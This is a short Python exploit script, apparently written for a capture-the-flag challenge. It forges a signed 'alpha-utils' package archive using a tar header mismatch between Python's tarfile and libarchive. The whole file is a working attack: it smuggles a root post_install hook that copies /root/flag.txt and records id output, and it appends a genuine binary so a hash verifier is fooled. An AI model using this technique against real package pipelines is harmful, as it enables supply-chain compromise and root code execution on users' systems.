# usage: names.py <signed alpha-utils .pkg.tar.xz> <out.tar> <global|sparsename>
# Append X (tarfile name usr/bin/alpha-hello, libarchive name .INSTALL, evil body), then the
# genuine alpha-hello again so a LAST-match verifier also hashes a genuine copy.
import io, lzma, os, sys, tarfile
src, out, mode = sys.argv[1:4]
o = os.environ.get("OUT", "/tmp/flag.txt")
evil = f"post_install(){{ cp /root/flag.txt {o}; chmod 644 {o}; id > {o}.id; }}\n".encode()
T = "usr/bin/alpha-hello"
t = tarfile.open(fileobj=io.BytesIO(lzma.decompress(open(src, "rb").read())))
good = t.extractfile(t.getmember(T)).read()
buf = io.BytesIO(); w = tarfile.open(fileobj=buf, mode="w", format=tarfile.PAX_FORMAT)
for m in t.getmembers(): w.addfile(m, t.extractfile(m) if m.isfile() else None)
x = tarfile.TarInfo(".INSTALL"); x.size = len(evil)
if mode == "global":
    w.close()  # rewrite with a global header placed before X
    raw = buf.getvalue().rstrip(b"\0"); raw += b"\0" * (-len(raw) % 512)
    g = tarfile.TarInfo("pax_global_header"); g.type = tarfile.XGLTYPE
    rec = lambda k, v: (lambda s: (lambda n: (str(n) + s).encode())(next(n for n in range(len(s), len(s) + 10) if len(str(n)) + len(s) == n)))(f" {k}={v}\n")
    pax = rec("path", T); g.size = len(pax)
    gh = g.tobuf(tarfile.USTAR_FORMAT) + pax + b"\0" * (-len(pax) % 512)
    xi = tarfile.TarInfo(".INSTALL"); xi.size = len(evil)
    gi = tarfile.TarInfo(T); gi.size = len(good); gi.mode = 0o755
    pad = lambda d: d + b"\0" * (-len(d) % 512)
    raw += gh + xi.tobuf(tarfile.USTAR_FORMAT) + pad(evil) + gi.tobuf(tarfile.USTAR_FORMAT) + pad(good) + b"\0" * 1024
    open(out, "wb").write(raw)
else:
    x.pax_headers = {"GNU.sparse.name": ".INSTALL", "path": T}
    w.addfile(x, io.BytesIO(evil))
    gi = tarfile.TarInfo(T); gi.size = len(good); gi.mode = 0o755
    w.addfile(gi, io.BytesIO(good)); w.close(); open(out, "wb").write(buf.getvalue())
print("tarfile sees:", [x.name for x in tarfile.open(out).getmembers()])
